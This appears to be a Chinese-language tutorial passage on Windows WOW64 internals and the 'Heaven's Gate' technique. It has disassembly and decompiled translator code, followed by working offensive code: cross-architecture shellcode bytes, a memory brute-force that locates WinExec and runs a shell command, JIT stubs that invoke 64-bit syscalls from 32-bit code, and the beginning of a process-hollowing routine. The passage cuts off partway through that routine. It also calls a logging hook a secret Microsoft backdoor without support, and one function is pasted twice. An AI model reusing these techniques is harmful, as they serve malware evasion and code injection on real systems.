.text:4B2F67C0                                ; __stdcall ZwOpenProcess(x, x, x, x)
.text:4B2F67C0                                                public _ZwOpenProcess@16
.text:4B2F67C0                                _ZwOpenProcess@16 proc near             ; CODE XREF: RtlpQueryCriticalSectionOwner(x,x)+4E↓p
.text:4B2F67C0                                                                        ; RtlQueryProcessDebugInformation(x,x,x)+131↓p ...
.text:4B2F67C0 000 B8 26 00 00 00                             mov     eax, 26h ; '&'  ; NtOpenProcess
.text:4B2F67C5 000 BA 30 8C 31 4B                             mov     edx, offset _Wow64SystemServiceCall@0 ; Wow64SystemServiceCall()
.text:4B2F67CA 000 FF D2                                      call    edx ; Wow64SystemServiceCall() ; Indirect Call Near Procedure
.text:4B2F67CC 000 C2 10 00                                   retn    10h             ; Return Near from Procedure
.text:4B2F67CC                                _ZwOpenProcess@16 endp
```

例如上面26h即为系统函数识别码，该识别码其实是个结构，两个成员组成一个二维矩阵索引值。

```c++
typedef struct _WOW64_SYSTEM_SERVICE{
    USHORT SystemCallNumber:12; //函数识别码
    USHOT ServiceTableIndex:4; //系统函数表辨识码
}WOW64_SYSTEM_SERVICE,*PWOW64_SYSTEM_SERVICE;
```

该二维矩阵即为`wow64!sdwhnt32JumpTable`全域指针表：

```
.rdata:00000001800385F0 30 34 01 80 01 00 00 00     sdwhnt32JumpTable dq offset whNtAccessCheck
.rdata:00000001800385F0                                                                     ; DATA XREF: .rdata:sdwhnt32↑o
.rdata:00000001800385F8 D0 66 03 80 01 00 00 00                     dq offset whNtWorkerFactoryWorkerReady
.rdata:0000000180038600 40 5D 02 80 01 00 00 00                     dq offset whNtAcceptConnectPort
.rdata:0000000180038608 30 C2 02 80 01 00 00 00                     dq offset whNtMapUserPhysicalPagesScatter
.rdata:0000000180038610 10 66 03 80 01 00 00 00                     dq offset whNtWaitForSingleObject
.rdata:0000000180038618 90 79 00 80 01 00 00 00                     dq offset whNtCallbackReturn
.rdata:0000000180038620 C0 DC 01 80 01 00 00 00                     dq offset whNtReadFile
.rdata:0000000180038628 F0 A9 02 80 01 00 00 00                     dq offset whNtDeviceIoControlFile
.rdata:0000000180038630 70 E3 01 80 01 00 00 00                     dq offset whNtWriteFile
;...
```

翻译机函数程式码如下：

```c++
__int64 __fastcall Wow64SystemServiceEx(unsigned int a1, __int64 a2) {
  struct _TEB *v3; // rbx
  __int64 v4; // r8
  __int64 v5; // rdx
  struct _TEB *v6; // rdi
  __int64 SpareUlong0; // rax
  PVOID *v8; // r14
  __int64 (__fastcall *v9)(__int64); // rsi
  PVOID *v10; // rdi
  __int64 **v11; // rbx
  __int64 *v12; // rax
  __int64 v13; // rcx
  __int64 *v15; // rcx
  unsigned int VirtualMemory; // [rsp+20h] [rbp-898h]
  PVOID v17; // [rsp+38h] [rbp-880h] BYREF
  int v18; // [rsp+40h] [rbp-878h]
  char v19[8]; // [rsp+48h] [rbp-870h] BYREF
  __int64 v20; // [rsp+50h] [rbp-868h]
  int v21; // [rsp+58h] [rbp-860h]
  int v22; // [rsp+5Ch] [rbp-85Ch]
  unsigned int v23; // [rsp+60h] [rbp-858h]
  char v24; // [rsp+64h] [rbp-854h]
  PVOID *v25; // [rsp+68h] [rbp-850h]
  PVOID v26; // [rsp+70h] [rbp-848h] BYREF
  _QWORD v27[259]; // [rsp+78h] [rbp-840h] BYREF
  __int64 v28; // [rsp+890h] [rbp-28h] BYREF
  v17 = NtCurrentTeb()->TlsSlots[12];
  v3 = 0LL;
  v18 = 0;
  NtCurrentTeb()->TlsSlots[12] = &v17;
  v4 = (a1 >> 12) & 3;
  v5 = a1 & 0xFFF;
  if ( (unsigned int)v5 > LODWORD(ServiceTables[3 * v4 + 1]) ) { //先检查二维索引值是否在指针表范围内
    VirtualMemory = -1073741796;
    goto LABEL_22;
  }
  v6 = NtCurrentTeb();
  SpareUlong0 = (int)v6->SpareUlong0;
  if ( (_DWORD)SpareUlong0 ){
    if ( (int)SpareUlong0 < 0 )
      v3 = v6;
    else
      v3 = (struct _TEB *)((char *)v6 + SpareUlong0);
  }
  v8 = &v6->TlsSlots[3];
  v25 = &v6->TlsSlots[3];
  v26 = v6->TlsSlots[3];
  v27[1] = v27;
  v27[0] = v27;
  v27[2] = &v28;
  v6->TlsSlots[3] = &v26;
  v9 = *(__int64 (__fastcall **)(__int64))(*(_QWORD *)&ServiceTables[3 * v4] + 8 * v5); //从sdwhnt32JumpTable中提取对应回调函数指针 并呼叫该指针完成一次32位系统中断仿真
  v21 = (a1 >> 12) & 3;
  v22 = a1 & 0xFFF;
  v6->LastErrorValue = HIDWORD(v3->NtTib.Self);
  if ( pfnWow64LogSystemService ) {
    v20 = a2
    v24 = 0;
    Wow64LogSystemServiceWrapper(v19);
    VirtualMemory = v9(a2);
    v24 = 1;
    v23 = VirtualMemory;
    Wow64LogSystemServiceWrapper(v19);
  }
  else if ( v9 == whNtCallbackReturn ) //为一些高频使用的系统API进行加速效能考量 不用真的送出64位系统中断也能完成此次系统中断仿真
    VirtualMemory = whNtCallbackReturn(a2);
  else if ( v9 == whNtGetWriteWatch )
    VirtualMemory = whNtGetWriteWatch(a2);
  else if ( v9 == whNtSetTimerEx )
    VirtualMemory = whNtSetTimerEx(a2);
  else if ( v9 == whNtFreeVirtualMemory )
    VirtualMemory = whNtFreeVirtualMemory(a2);
  else if ( v9 == whNtAllocateVirtualMemory )
    VirtualMemory = whNtAllocateVirtualMemory(a2);
  else
    VirtualMemory = v9(a2);
  HIDWORD(v3->NtTib.Self) = v6->LastErrorValue;
  v10 = (PVOID *)*v8;
  v11 = (__int64 **)((char *)*v8 + 8);
  v12 = *v11;
  v13 = **v11;
  if ( (__int64 **)(*v11)[1] != v11 || *(__int64 **)(v13 + 8) != v12 )
LABEL_25:
    __fastfail(3u);
  *v11 = (__int64 *)v13;
  for ( *(_QWORD *)(v13 + 8) = v11; v12 != (__int64 *)v11; v15[1] = (__int64)v11 ) {
    RtlFreeHeap(NtCurrentPeb()->ProcessHeap, 0, v12);
    v12 = *v11;
    v15 = (__int64 *)**v11;
    if ( (__int64 **)(*v11)[1] != v11 || (__int64 *)v15[1] != v12 )
      goto LABEL_25;
    *v11 = v15;
  }
  *v8 = *v10;
LABEL_22:
  NtCurrentTeb()->TlsSlots[12] = v17;
  if ( *(_DWORD *)(Wow64InfoPtr + 8) && (v18 & 3) == 0 && (v18 & 4) == 0 )
    Wow64SetupForInstrumentationReturn();
  return VirtualMemory;
}
```

其中在上述57~63行为微软偷偷设计的暗门，可监控全电脑上所有正在运行的WOW64进程呼叫了哪些32位NtAPI并允许在呼叫前修改参数或修改呼叫的返回值。其内部先确认系统槽是否有wow64log.dll，有则调用前告知系统函数欲参数，调用后通知执行结果。

对于翻译过程，例如`whNtOpenProcess`。WOW64翻译层即为将遵守x86呼叫约制的原始32位系统中断的参数内容重新解析，并以对应64位资料结构重新封装，最终以x64呼叫约制对ntdll64.dll导出的API进行调用。

```c++
NTSTATUS __fastcall whNtOpenProcess(unsigned int *a1) {
  _DWORD *v1; // rsi
  ACCESS_MASK v2; // r14d
  struct _CLIENT_ID *v3; // rbx
  void **v4; // rdi
  struct _CLIENT_ID *p_ClientId; // r9
  NTSTATUS result; // eax
  __int64 v7; // [rsp+0h] [rbp-68h] BYREF
  int v8; // [rsp+20h] [rbp-48h]
  __int64 v9; // [rsp+28h] [rbp-40h] BYREF
  POBJECT_ATTRIBUTES ObjectAttributes; // [rsp+30h] [rbp-38h] BYREF
  __int64 *v11; // [rsp+38h] [rbp-30h]
  struct _CLIENT_ID ClientId; // [rsp+40h] [rbp-28h] BYREF
  v11 = &v7;
  v1 = (_DWORD *)*a1;
  v2 = a1[1];
  v3 = (struct _CLIENT_ID *)a1[3];
  v9 = 0LL;
  v4 = (void **)((unsigned __int64)&v9 & -(__int64)((_DWORD)v1 != 0));
  v8 = Wow64ShallowThunkAllocObjectAttributes32TO64_FNC(a1[2], &ObjectAttributes);
  if ( v8 < 0 )
    local_unwind_0(v11, &loc_18000BDA6);
  else if ( (_DWORD)v3 ) {
    p_ClientId = &ClientId;
    ClientId.UniqueThread = (HANDLE)SHIDWORD(v3->UniqueProcess);
    ClientId.UniqueProcess = (HANDLE)SLODWORD(v3->UniqueProcess);
    goto LABEL_4;
  }
  p_ClientId = v3;
LABEL_4:
  result = NtOpenProcess(v4, v2, ObjectAttributes, p_ClientId); //发出最后对原生系统64位系统中断
  if ( (_DWORD)v1 )
    *v1 = *(_DWORD *)v4;
  return result;
}
```

### x96 Shellcode

能够不论系统为x86还是x64，都能运行的Shellcode称为x96 Shellcode：

```
; yasm -f bin -o x96shell_msgbox x96shell_msgbox.asm
section .text
bits 32
_main:
call entry
entry:
mov ax, cs
sub ax, 0x23
jz retTo32b
nop

retTo64b:
add dword [esp], b64_shellcode-entry
ret
retTo32b:
add dword [esp], b32_shellcode-entry
ret

; 64 bit shellcode - FatalAppExitA(0, "64bit Hello!") 64位Shellcode
b64_shellcode:
db 0xE9, 0x2B, 0x01, 0x00, 0x00, 0x90, 0x4C, 0x8D, ...     0x41, 0x02, 0x31, 0xC0, 0x66, 0x83, 0x39, 0x00, 0x74, 0x1E, 0x41, 0x0F, 0xB7, 0x08, 0x49, 0x83, 0xC0, 0x02, 0x89, 0xCA, 0x83, 0xCA, 0x20, 0x0F, 0xB7, 0xD2, 0x01, 0xD0, 0xC1, 0xC8, 0x08, 0x66, 0x85, 0xC9, 0x75, 0xE6, 0xC3, 0x0F, 0x1F, 0x00, 0xC3, 0x4C, 0x8D, 0x41, 0x01, 0x31, 0xC0, 0x80, 0x39, 0x00, 0x74, 0x24, 0x0F, 0x1F, 0x40, 0x00, 0x41, 0x0F, 0xB6, 0x08, 0x49, 0x83, 0xC0, 0x01, 0x89, 0xCA, 0x83, 0xCA, 0x20, 0x0F, 0xBE, 0xD2, 0x01, 0xD0, 0xC1, 0xC8, 0x08, 0x84, 0xC9, 0x75, 0xE7, 0xC3, 0x66, 0x0F, 0x1F, 0x44, 0x00, 0x00, 0xC3, 0x65, 0x48, 0x8B, 0x04, 0x25, 0x60, 0x00, 0x00, 0x00, 0x48, 0x8B, 0x40, 0x18, 0x4C, 0x8B, 0x48, 0x20, 0x4C, 0x8D, 0x50, 0x20, 0x4D, 0x39, 0xD1, 0x74, 0x2F, 0x48, 0x83, 0xEC, 0x28, 0x41, 0x89, 0xCB, 0xEB, 0x08, 0x4D, 0x8B, 0x09, 0x4D, 0x39, 0xD1, 0x74, 0x17, 0x49, 0x8B, 0x49, 0x50, 0xE8, 0x71, 0xFF, 0xFF, 0xFF, 0x44, 0x39, 0xD8, 0x75, 0xEA, 0x49, 0x8B, 0x41, 0x20, 0x48, 0x83, 0xC4, 0x28, 0xC3, 0x31, 0xC0, 0x48, 0x83, 0xC4, 0x28, 0xC3, 0x31, 0xC0, 0xC3, 0x57, 0x56, 0x53, 0x48, 0x83, 0xEC, 0x20, 0x48, 0x63, 0x41, 0x3C, 0x8B, 0xB4, 0x01, 0x88, 0x00, 0x00, 0x00, 0x85, 0xF6, 0x74, 0x42, 0x48, 0x01, 0xCE, 0x8B, 0x46, 0x18, 0x85, 0xC0, 0x74, 0x38, 0x44, 0x8B, 0x4E, 0x20, 0x89, 0xD7, 0x49, 0x89, 0xCB, 0x45, 0x31, 0xD2, 0x8D, 0x58, 0xFF, 0x49, 0x01, 0xC9, 0xEB, 0x03, 0x4D, 0x89, 0xC2, 0x4D, 0x85, 0xC9, 0x74, 0x0F, 0x41, 0x8B, 0x09, 0x4C, 0x01, 0xD9, 0xE8, 0x3D, 0xFF, 0xFF, 0xFF, 0x39, 0xF8, 0x74, 0x18, 0x4D, 0x8D, 0x42, 0x01, 0x49, 0x83, 0xC1, 0x04, 0x4C, 0x39, 0xD3, 0x75, 0xDC, 0x48, 0x83, 0xC4, 0x20, 0x31, 0xC0, 0x5B, 0x5E, 0x5F, 0xC3, 0x90, 0x8B, 0x46, 0x24, 0x4B, 0x8D, 0x14, 0x53, 0x0F, 0xB7, 0x14, 0x02, 0x8B, 0x46, 0x1C, 0x49, 0x8D, 0x14, 0x93, 0x8B, 0x04, 0x02, 0x48, 0x83, 0xC4, 0x20, 0x5B, 0x5E, 0x5F, 0x4C, 0x01, 0xD8, 0xC3, 0x48, 0xB8, 0x46, 0x61, 0x74, 0x61, 0x6C, 0x41, 0x70, 0x70, 0x57, 0x56, 0x53, 0x48, 0x83, 0xEC, 0x40, 0x48, 0x89, 0x44, 0x24, 0x32, 0x48, 0x8D, 0x4C, 0x24, 0x32, 0xB8, 0x41, 0x00, 0x00, 0x00, 0xC7, 0x44, 0x24, 0x3A, 0x45, 0x78, 0x69, 0x74, 0x66, 0x89, 0x44, 0x24, 0x3E, 0xE8, 0xCF, 0xFE, 0xFF, 0xFF, 0x89, 0xC7, 0x65, 0x48, 0x8B, 0x04, 0x25, 0x60, 0x00, 0x00, 0x00, 0x48, 0x8B, 0x40, 0x18, 0x48, 0x8B, 0x58, 0x20, 0x48, 0x8D, 0x70, 0x20, 0x48, 0x39, 0xDE, 0x75, 0x0A, 0xEB, 0x45, 0x48, 0x8B, 0x1B, 0x48, 0x39, 0xDE, 0x74, 0x10, 0x48, 0x8B, 0x4B, 0x20, 0x89, 0xFA, 0xE8, 0x1A, 0xFF, 0xFF, 0xFF, 0x48, 0x85, 0xC0, 0x74, 0xE8, 0xC7, 0x44, 0x24, 0x2D, 0x6C, 0x6C, 0x6F, 0x21, 0x48, 0x8D, 0x54, 0x24, 0x25, 0x31, 0xC9, 0x48, 0xBF, 0x36, 0x34, 0x62, 0x69, 0x74, 0x20, 0x48, 0x65, 0x48, 0x89, 0x7C, 0x24, 0x25, 0xC6, 0x44, 0x24, 0x31, 0x00, 0xFF, 0xD0, 0x48, 0x83, 0xC4, 0x40, 0x5B, 0x5E, 0x5F, 0xC3, 0x31, 0xC0, 0xEB, 0xCF, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90

; 32 bit shellcode - FatalAppExitA(0, "32bit Hello!") 32位Shellcode
b32_shellcode:
db 0xE9, 0x1E, 0x01, 0x00, 0x00, 0x90, 0x66, 0x83, ...     0x39, 0x00, 0x74, 0x24, 0x53, 0x31, 0xC0, 0x8D, 0x59, 0x02, 0x0F, 0xB7, 0x0B, 0x83, 0xC3, 0x02, 0x89, 0xCA, 0x83, 0xCA, 0x20, 0x0F, 0xB7, 0xD2, 0x01, 0xD0, 0xC1, 0xC8, 0x08, 0x66, 0x85, 0xC9, 0x75, 0xE8, 0x5B, 0xC3, 0x8D, 0x74, 0x26, 0x00, 0x31, 0xC0, 0xC3, 0x80, 0x39, 0x00, 0x74, 0x28, 0x53, 0x31, 0xC0, 0x8D, 0x59, 0x01, 0x66, 0x90, 0x0F, 0xB6, 0x0B, 0x83, 0xC3, 0x01, 0x89, 0xCA, 0x83, 0xCA, 0x20, 0x0F, 0xBE, 0xD2, 0x01, 0xD0, 0xC1, 0xC8, 0x08, 0x84, 0xC9, 0x75, 0xE9, 0x5B, 0xC3, 0x8D, 0xB4, 0x26, 0x00, 0x00, 0x00, 0x00, 0x31, 0xC0, 0xC3, 0x57, 0x56, 0x53, 0x64, 0xA1, 0x30, 0x00, 0x00, 0x00, 0x8B, 0x40, 0x0C, 0x8B, 0x58, 0x14, 0x8D, 0x70, 0x14, 0x39, 0xF3, 0x74, 0x27, 0x89, 0xCF, 0xEB, 0x09, 0x8D, 0x76, 0x00, 0x8B, 0x1B, 0x39, 0xF3, 0x74, 0x1A, 0x8B, 0x4B, 0x28, 0xE8, 0x78, 0xFF, 0xFF, 0xFF, 0x39, 0xF8, 0x75, 0xEE, 0x8B, 0x43, 0x10, 0x5B, 0x5E, 0x5F, 0xC3, 0x8D, 0xB4, 0x26, 0x00, 0x00, 0x00, 0x00, 0x5B, 0x31, 0xC0, 0x5E, 0x5F, 0xC3, 0x8B, 0x41, 0x3C, 0x8B, 0x44, 0x01, 0x78, 0x85, 0xC0, 0x74, 0x6F, 0x55, 0x01, 0xC8, 0x57, 0x56, 0x53, 0x83, 0xEC, 0x08, 0x8B, 0x78, 0x18, 0x89, 0x44, 0x24, 0x04, 0x85, 0xFF, 0x74, 0x28, 0x8B, 0x58, 0x20, 0x89, 0x14, 0x24, 0x89, 0xCE, 0x31, 0xED, 0x01, 0xCB, 0x85, 0xDB, 0x74, 0x0E, 0x8B, 0x0B, 0x01, 0xF1, 0xE8, 0x55, 0xFF, 0xFF, 0xFF, 0x3B, 0x04, 0x24, 0x74, 0x1D, 0x83, 0xC5, 0x01, 0x83, 0xC3, 0x04, 0x39, 0xEF, 0x75, 0xE4, 0x83, 0xC4, 0x08, 0x31, 0xC0, 0x5B, 0x5E, 0x5F, 0x5D, 0xC3, 0x89, 0xF6, 0x8D, 0xBC, 0x27, 0x00, 0x00, 0x00, 0x00, 0x8B, 0x7C, 0x24, 0x04, 0x8D, 0x04, 0x6E, 0x03, 0x47, 0x24, 0x0F, 0xB7, 0x00, 0x8D, 0x04, 0x86, 0x03, 0x47, 0x1C, 0x03, 0x30, 0x83, 0xC4, 0x08, 0x5B, 0x89, 0xF0, 0x5E, 0x5F, 0x5D, 0xC3, 0x90, 0x31, 0xC0, 0xC3, 0x57, 0xB8, 0x41, 0x00, 0x00, 0x00, 0x56, 0x53, 0x83, 0xEC, 0x30, 0x8D, 0x4C, 0x24, 0x22, 0xC7, 0x44, 0x24, 0x22, 0x46, 0x61, 0x74, 0x61, 0xC7, 0x44, 0x24, 0x26, 0x6C, 0x41, 0x70, 0x70, 0xC7, 0x44, 0x24, 0x2A, 0x45, 0x78, 0x69, 0x74, 0x66, 0x89, 0x44, 0x24, 0x2E, 0xE8, 0xDF, 0xFE, 0xFF, 0xFF, 0x89, 0xC7, 0x64, 0xA1, 0x30, 0x00, 0x00, 0x00, 0x8B, 0x40, 0x0C, 0x8B, 0x58, 0x14, 0x8D, 0x70, 0x14, 0x39, 0xDE, 0x75, 0x0D, 0xEB, 0x55, 0x90, 0x8D, 0x74, 0x26, 0x00, 0x8B, 0x1B, 0x39, 0xDE, 0x74, 0x0E, 0x8B, 0x4B, 0x10, 0x89, 0xFA, 0xE8, 0x26, 0xFF, 0xFF, 0xFF, 0x85, 0xC0, 0x74, 0xEC, 0x8D, 0x54, 0x24, 0x15, 0xC7, 0x44, 0x24, 0x15, 0x33, 0x32, 0x62, 0x69, 0xC7, 0x44, 0x24, 0x19, 0x74, 0x20, 0x48, 0x65, 0xC7, 0x44, 0x24, 0x1D, 0x6C, 0x6C, 0x6F, 0x21, 0xC6, 0x44, 0x24, 0x21, 0x00, 0x89, 0x54, 0x24, 0x04, 0xC7, 0x04, 0x24, 0x00, 0x00, 0x00, 0x00, 0xFF, 0xD0, 0x83, 0xEC, 0x08, 0x83, 0xC4, 0x30, 0x5B, 0x5E, 0x5F, 0xC3, 0x8D, 0x74, 0x26, 0x00, 0x31, 0xC0, 0xEB, 0xC0, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90
```

### 滥用天堂之门暴搜记忆体

经典Shellcode技巧是通过FS:30h或GS:60h取得当前TEB，再找PEB和Ldr，获得当前已挂载的记忆体模组有哪些，找到对应模组基址就能以PE攀爬技巧取出导出的API的绝对地址。这种方法容易被发现，这里可滥用天堂之门暴力搜索记忆体。

这里直接透过天堂之门，用API的系统函数识别码呼叫即可，不必定位API绝对地址。其中TEB+C0h处用于摆放`wow64cpu!X86SwitchTo64BitMode`绝对地址。

```c++
#include <Windows.h>
#include <iostream>
#pragma warning(disable:4996)
bool isMemExist(size_t addr) {
    int retv;
    __asm {
        xor ebx, ebx
        push[addr]
        push ebx
        push ebx
        push ebx
        mov eax, 0x29              // ZwAccessCheckAndAuditAlarm 用于确定一块记忆体存在与否
        call dword ptr fs : [0xc0] // Heaven's Gate 呼叫天堂之门
        add esp, 0x0c
        pop edx
        mov[retv], eax
    };
    return char(retv) != 5;
};
size_t bruteSearch_WinAPI(PCSTR apiName) {
    for (size_t addr = 0x1000; addr < 0xFF000000; addr += 0x1000) //0x1000为一个分页大小
        if (isMemExist(addr))
            if (PIMAGE_DOS_HEADER(addr)->e_magic == IMAGE_DOS_SIGNATURE) {
                char modulePath[MAX_PATH];
                GetModuleFileNameA(HMODULE(addr), modulePath, sizeof(modulePath));
                printf("[+] detect %s at %p\n", modulePath, addr);
                // parse export table
                auto nth = PIMAGE_NT_HEADERS(addr + PIMAGE_DOS_HEADER(addr)->e_lfanew);
                if (auto rva = nth->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress) {
                    auto eat = PIMAGE_EXPORT_DIRECTORY(addr + rva);
                    auto nameArr = PDWORD(addr + eat->AddressOfNames);
                    auto funcArr = PDWORD(addr + eat->AddressOfFunctions);
                    auto nameOrd = PWORD(addr + eat->AddressOfNameOrdinals);
                    for (size_t i = 0; i < eat->NumberOfFunctions; i++)
                        if (!stricmp(PCHAR(addr + nameArr[i]), apiName))
                            return addr + funcArr[nameOrd[i]];
                };
            };
    return 0;
};
int main() {
    if (auto ptrWinExec = bruteSearch_WinAPI("WinExec"))
        (decltype(&WinExec)(ptrWinExec))("cmd /c whoami && pause", 1);
    return 0;
};
```

### 天堂圣杯

主要通过滥用切换CS来改变当前英特尔解析指令集。这里涉及两套巨集，一个是32位运行下切换至64位使用的巨集，另一个是64位运行下切换回32位使用的巨集。64位TEB和PEB记载的资讯是64位的，得用下面些函数读取4GB以上资料内容，并用`memcpy64`拷贝资料：

```c++
auto memcpy64 = ((void(cdecl*)(ULONG64, ULONG64, ULONG64))((PCSTR)
    // enter 64 bit mode 切换至64位模式
    "\x6a\x33\xe8\x00\x00\x00\x00\x83\x04\x24\x05\xcb"
    // memcpy for 64 bit 读取起点RSI 写入起点RDI 拷贝用rep movs [rdi],[rsi]
    "\x67\x48\x8b\x7c\x24\x04\x67\x48\x8b\x74\x24\x0c\x67\x48\x8b\x4c\x24\x14\xf3\xa4"
    // exit 64 bit mode 切换回64位模式
    "\xe8\x00\x00\x00\x00\xc7\x44\x24\x04\x23\x00\x00\x00\x83\x04\x24\x0d\xcb\xc3"
));
PEB64* getPtr_Peb64() { //泄露当前WOW64进程中64位PEB环境资讯块位址
    // mov eax,gs:[00000060]; ret
    return ((PEB64 * (*)()) & "\x65\xA1\x60\x00\x00\x00\xC3")();
}
string get64b_CSTR(ULONG64 ptr64bStr) { //将4GB位址以上的字符数组字符串或宽字符数组字符串拷贝到32位变数中 以string资料结构储存
    CHAR szBuf[MAX_PATH];
    memcpy64((ULONG64)&szBuf, ptr64bStr, sizeof(szBuf));
    return *new string(szBuf);
}
wstring get64b_WSTR(ULONG64 ptr64bStr) { //将4GB位址以上的字符数组字符串或宽字符数组字符串拷贝到32位变数中 以wstring资料结构储存
    WCHAR szBuf[MAX_PATH];
    memcpy64((ULONG64)&szBuf, ptr64bStr, sizeof(szBuf));
    return *new wstring(szBuf);
}
UINT64 getPtr_Module64(const wchar_t* szDllName) { //泄露任意指定名称的64位DLL映像基址
    PEB_LDR_DATA64 ldrNode = {};
    LDR_DATA_TABLE_ENTRY64 currNode = {};
    // fetch ldr head node
    memcpy64((ULONG64)&ldrNode, (ULONG64)getPtr_Peb64()->Ldr, sizeof(ldrNode));
    // read the first ldr node (should be the current EXE module)
    for (ULONG64 ptrCurr = ldrNode.InLoadOrderModuleList.Flink;; ptrCurr = currNode.InLoadOrderLinks.Flink) {
        memcpy64((ULONG64)&currNode, ptrCurr, sizeof(currNode));
        if (wcsstr(szDllName, get64b_WSTR(currNode.BaseDllName.Buffer).c_str()))
            return currNode.DllBase;
    }
    return 0;
}
void getPtr_Wow64SystemServiceEx(UINT64 &value) {
    auto ptr_wow64Mod = getPtr_Module64(L"wow64.dll");
    printf("[v] current wow64.dll @ %llx\n", ptr_wow64Mod);
    char exeBuf[4096];
    memcpy64((ULONG)&exeBuf, ptr_wow64Mod, sizeof(exeBuf));
    auto k = PIMAGE_NT_HEADERS64(&exeBuf[0] + PIMAGE_DOS_HEADER(exeBuf)->e_lfanew);
    auto rvaExportTable = k->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    memcpy64((ULONG)&exeBuf, ptr_wow64Mod + rvaExportTable, sizeof(exeBuf));
    auto numOfNames = PIMAGE_EXPORT_DIRECTORY(exeBuf)->NumberOfNames;
    auto arrOfNames = new UINT32[numOfNames + 1], arrOfFuncs = new UINT32[numOfNames + 1];
    auto addrOfNameOrds = new UINT16[numOfNames + 1];
    memcpy64((ULONG)arrOfNames, ptr_wow64Mod + PIMAGE_EXPORT_DIRECTORY(exeBuf)->AddressOfNames, sizeof(UINT32) * numOfNames);
    memcpy64((ULONG)addrOfNameOrds, ptr_wow64Mod + PIMAGE_EXPORT_DIRECTORY(exeBuf)->AddressOfNameOrdinals, sizeof(UINT16) * numOfNames);
    memcpy64((ULONG)arrOfFuncs, ptr_wow64Mod + PIMAGE_EXPORT_DIRECTORY(exeBuf)->AddressOfFunctions, sizeof(UINT32) * numOfNames);
    for (size_t i = 0; i < numOfNames; i++) {
        auto currApiName = get64b_CSTR(ptr_wow64Mod + arrOfNames[i]);
        printf("[v] found export API -- %s\n", currApiName.c_str());
        if (strstr("Wow64SystemServiceEx", currApiName.c_str()))
            value = ptr_wow64Mod + arrOfFuncs[addrOfNameOrds[i]];
    }
}
```

接下来定位当前WOW64进程中64位天堂翻译机函数`wow64!Wow64SystemServiceEx`绝对地址：

```c++
void getPtr_Wow64SystemServiceEx(UINT64 &value) {
    auto ptr_wow64Mod = getPtr_Module64(L"wow64.dll");
    printf("[v] current wow64.dll @ %llx\n", ptr_wow64Mod);
    char exeBuf[4096];
    memcpy64((ULONG)&exeBuf, ptr_wow64Mod, sizeof(exeBuf));
    auto k = PIMAGE_NT_HEADERS64(&exeBuf[0] + PIMAGE_DOS_HEADER(exeBuf)->e_lfanew);
    auto rvaExportTable = k->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    memcpy64((ULONG)&exeBuf, ptr_wow64Mod + rvaExportTable, sizeof(exeBuf));
    auto numOfNames = PIMAGE_EXPORT_DIRECTORY(exeBuf)->NumberOfNames;
    auto arrOfNames = new UINT32[numOfNames + 1], arrOfFuncs = new UINT32[numOfNames + 1];
    auto addrOfNameOrds = new UINT16[numOfNames + 1];
    memcpy64((ULONG)arrOfNames, ptr_wow64Mod + PIMAGE_EXPORT_DIRECTORY(exeBuf)->AddressOfNames, sizeof(UINT32) * numOfNames);
    memcpy64((ULONG)addrOfNameOrds, ptr_wow64Mod + PIMAGE_EXPORT_DIRECTORY(exeBuf)->AddressOfNameOrdinals, sizeof(UINT16) * numOfNames);
    memcpy64((ULONG)arrOfFuncs, ptr_wow64Mod + PIMAGE_EXPORT_DIRECTORY(exeBuf)->AddressOfFunctions, sizeof(UINT32) * numOfNames);
    for (size_t i = 0; i < numOfNames; i++) {
        auto currApiName = get64b_CSTR(ptr_wow64Mod + arrOfNames[i]);
        printf("[v] found export API -- %s\n", currApiName.c_str());
        if (strstr("Wow64SystemServiceEx", currApiName.c_str()))
            value = ptr_wow64Mod + arrOfFuncs[addrOfNameOrds[i]];
    }
}
```

天堂圣杯核心函数：

```c++
int NtAPI(const char* szNtApiToCall, ...) {
    PCHAR jit_stub;
    PCHAR apiAddr = PCHAR(getBytecodeOfNtAPI(szNtApiToCall));
    static uint64_t ptrTranslator(0);
    if (!ptrTranslator)
        getPtr_Wow64SystemServiceEx(ptrTranslator); //取得天堂翻译机地址并保存
    static uint8_t stub_template[] = {
        /* +00 - mov eax, 00000000      */ 0xB8, 0x00, 0x00, 0x00, 0x00,
        /* +05 - mov edx, ds:[esp+0x4]  */ 0x8b, 0x54, 0x24, 0x04,
        /* +09 - mov    ecx,eax         */ 0x89, 0xC1,
        /* +0B - enter 64 bit mode      */ 0x6A, 0x33, 0xE8, 0x00, 0x00, 0x00, 0x00, 0x83, 0x04, 0x24, 0x05, 0xCB,
        /* +17 - xchg r14, rsp */        0x49, 0x87, 0xE6,
        /* +1A - call qword ptr [DEADBEEF] */ 0xFF, 0x14, 0x25, 0xEF, 0xBE, 0xAD, 0xDE,
        /* +21 - xchg r14, rsp */ 0x49, 0x87, 0xE6,
        /* +24 - exit 64 bit mode  */ 0xE8, 0x0, 0x0, 0, 0, 0xC7,0x44, 0x24, 4, 0x23, 0, 0, 0, 0x83, 4, 0x24, 0xD, 0xCB,
        0xc3,
    };
    jit_stub = (PCHAR)VirtualAlloc(0, sizeof(stub_template), MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    memcpy(jit_stub, stub_template, sizeof(stub_template));
    va_list    args;
    va_start(args, szNtApiToCall);
    *((uint32_t*)&jit_stub[0x01]) = *(uint32_t*)&apiAddr[1];
    *((uint32_t*)&jit_stub[0x1d]) = (size_t)&ptrTranslator;
    auto ret = ((NTSTATUS(__cdecl*)(...))jit_stub)(args);
    return ret;
}
```

滥用天堂翻译机达成的Process Hollowing技巧如下：

```c++
int RunPortableExecutable(void* Image) {
    IMAGE_DOS_HEADER* DOSHeader; // For Nt DOS Header symbols
    IMAGE_NT_HEADERS* NtHeader; // For Nt PE Header objects & symbols
    IMAGE_SECTION_HEADER* SectionHeader;
    PROCESS_INFORMATION PI;
    STARTUPINFOA SI;
    CONTEXT* CTX;
    DWORD* ImageBase; //Base address of the image
    void* pImageBase; // Pointer to the image base
    int count;
    char CurrentFilePath[1024] = "C:\\Windows\\SysWOW64\\calc.exe";
    DOSHeader = PIMAGE_DOS_HEADER(Image); // Initialize Variable
    NtHeader = PIMAGE_NT_HEADERS(DWORD(Image) + DOSHeader->e_lfanew); // Initialize
